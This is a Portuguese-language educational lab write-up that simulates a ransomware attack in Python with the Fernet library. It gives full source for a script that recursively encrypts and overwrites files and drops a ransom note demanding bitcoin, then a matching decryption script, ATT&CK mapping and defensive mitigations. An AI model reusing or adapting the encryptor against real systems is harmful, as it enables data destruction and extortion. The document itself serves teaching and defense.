# Lab 11 — Simulação de Ransomware e Descriptografia com Python (Fernet)

## 1. Objetivo e Visão Geral
Este laboratório demonstra, em ambiente controlado e isolado, o funcionamento técnico de um ataque de **ransomware** utilizando criptografia simétrica com a biblioteca `cryptography` (`Fernet`) em Python. O objetivo é compreender como ocorre a geração de chaves, a varredura de diretórios, o sequestro (criptografia) de arquivos locais, a criação da nota de resgate e o processo reverso de recuperação de dados, além de mapear contramedidas defensivas (Blue Team).

> **Aviso Legal:** Todo o código e os testes apresentados neste documento foram executados exclusivamente para fins educacionais e de pesquisa em segurança ofensiva/defensiva, em ambiente local isolado (`test_files`).

---

## 2. Ambiente e Ferramentas Utilizadas
* **Sistema Operacional:** Windows (PowerShell)
* **Editor / IDE:** Visual Studio Code (VS Code)
* **Linguagem:** Python 3.x
* **Biblioteca Criptográfica:** `cryptography` (`cryptography.fernet.Fernet` — AES-128 em modo CBC com HMAC-SHA256)
* **Diretório de Trabalho:** `C:\Users\Ace&Nami\Documents\Malware`
* **Alvo Controlado:** Subdiretório `test_files` contendo arquivos fictícios (`dados_confidenciais` e `senhas.txt`)

---

## 3. Estado Inicial dos Arquivos (Antes do Ataque)
Antes da execução do payload simulado, a pasta `test_files` contém dois arquivos em texto claro (*plaintext*) para validar a integridade antes e depois do processo criptográfico.

* **Arquivo `dados_confidenciais`:**
  ![Conteúdo original de dados_confidenciais](images/01-dados-confidenciais-antes.png)

* **Arquivo `senhas.txt`:**
  ![Conteúdo original de senhas.txt](images/02-senhas-antes.png)

---

## 4. Etapa 1 — Desenvolvimento e Execução do Simulador (`ransoware.py`)

### 4.1. Estrutura do Código
O script `ransoware.py` divide-se em seis etapas lógicas:
1. **`gerar_chave()`**: Gera uma chave simétrica Fernet de 32 bytes codificada em Base64 URL-safe e a salva localmente em `chave.key`.
2. **`carregar_chave()`**: Lê os bytes da chave armazenada para uso na cifra.
3. **`criptografar_arquivo(arquivo, chave)`**: Lê o conteúdo binário de cada arquivo alvo, cifra os dados com `f.encrypt()` e sobrescreve o arquivo original.
4. **`encontrar_arquivos(diretorio)`**: Percorre recursivamente o diretório alvo (`os.walk`), ignorando o próprio script e arquivos `.key`.
5. **`criar_mensagem_regaste()`**: Gera o arquivo `LEIA ISSO.txt` simulando a nota de extorsão.
6. **`main()`**: Orquestra o fluxo completo de execução.

```python
from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. Mensagem de resgate
def criar_mensagem_regaste():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante\n")
        f.write("Depois disso,enviaremos a chave para recuperar seus dados")

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_regaste()
    print("Ransoware executado! Arquivos criptografados")

if __name__=="__main__":
    main()
```

### 4.2. Evidências do Código e Execução
* **Código-fonte (`ransoware.py` — Parte 1):**
  ![Código ransoware.py linhas 1 a 31](images/03-ransoware-codigo-parte1.png)

* **Código-fonte (`ransoware.py` — Parte 2):**
  ![Código ransoware.py linhas 32 a 53](images/04-ransoware-codigo-parte2.png)

* **Execução no Terminal PowerShell:**
  ![Execução de py ransoware.py no terminal](images/05-execucao-ransoware-terminal.png)

### 4.3. Impacto Pós-Criptografia
Após rodar `py ransoware.py`, o sistema gerou a chave simétrica (`chave.key`), criou o aviso `LEIA ISSO.txt` e cifrou os arquivos dentro de `test_files` (identificáveis pelo prefixo padrão de tokens Fernet `gAAAAAB...`):

* **Chave gerada (`chave.key`):**
  ![Chave simétrica gerada](images/06-chave-key-gerada.png)

* **Arquivo `senhas.txt` criptografado:**
  ![senhas.txt criptografado](images/07-senhas-criptografado.png)

* **Arquivo `dados_confidenciais` criptografado:**
  ![dados_confidenciais criptografado](images/08-dados-confidenciais-criptografado.png)

---

## 5. Etapa 2 — Recuperação e Descriptografia (`descriptografar.py`)

### 5.1. Estrutura do Código
Para reverter o impacto e restaurar os dados originais, o script `descriptografar.py` carrega a mesma chave simétrica (`chave.key`), percorre a pasta `test_files` e aplica `f.decrypt(dados)` em cada arquivo afetado.

```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__=="__main__":
    main()
```

### 5.2. Evidências da Descriptografia e Restauração
* **Código-fonte (`descriptografar.py` — Parte 1):**
  ![Código descriptografar.py linhas 1 a 18](images/09-descriptografar-codigo-parte1.png)

* **Código-fonte (`descriptografar.py` — Parte 2):**
  ![Código descriptografar.py linhas 19 a 32](images/10-descriptografar-codigo-parte2.png)

* **Execução no Terminal PowerShell:**
  ![Execução de py descriptografar.py no terminal](images/11-execucao-descriptografar-terminal.png)

* **Arquivo `senhas.txt` restaurado:**
  ![senhas.txt restaurado](images/12-senhas-restaurado.png)

* **Arquivo `dados_confidenciais` restaurado:**
  ![dados_confidenciais restaurado](images/13-dados-confidenciais-restaurado.png)

---

## 6. Mapeamento MITRE ATT&CK e Contramedidas (Blue Team)

### 6.1. Táticas e Técnicas Relacionadas
| Tática | Técnica (MITRE ATT&CK) | Descrição no Laboratório |
| :--- | :--- | :--- |
| **Discovery** | `T1083` — File and Directory Discovery | Varredura recursiva de pastas e arquivos via `os.walk()`. |
| **Impact** | `T1486` — Data Encrypted for Impact | Criptografia simétrica (AES-128 via Fernet) sobrescrevendo arquivos originais e criação de nota de resgate (`LEIA ISSO.txt`). |

### 6.2. Recomendações de Mitigação e Defesa
1. **Backups Imutáveis (Regra 3-2-1-1-0):** Manter cópias de segurança offline ou imutáveis (WORM) para garantir recuperação sem necessidade de pagamento ou posse da chave do atacante.
2. **Controle de Acesso à Pasta (Controlled Folder Access):** Habilitar recursos de proteção contra ransomware no EDR/Microsoft Defender para bloquear processos não autorizados de modificar arquivos em diretórios críticos.
3. **Detecção Comportamental (EDR/SIEM):** Monitorar picos anômalos de I/O em disco, alterações de entropia de arquivos (sinal típico de criptografia em massa) e execução de interpretadores (`python.exe`) modificando múltiplos arquivos em sequência rápida.
4. **Princípio do Menor Privilégio:** Restringir permissões de escrita em compartilhamentos de rede e pastas sensíveis apenas aos usuários e serviços estritamente necessários.
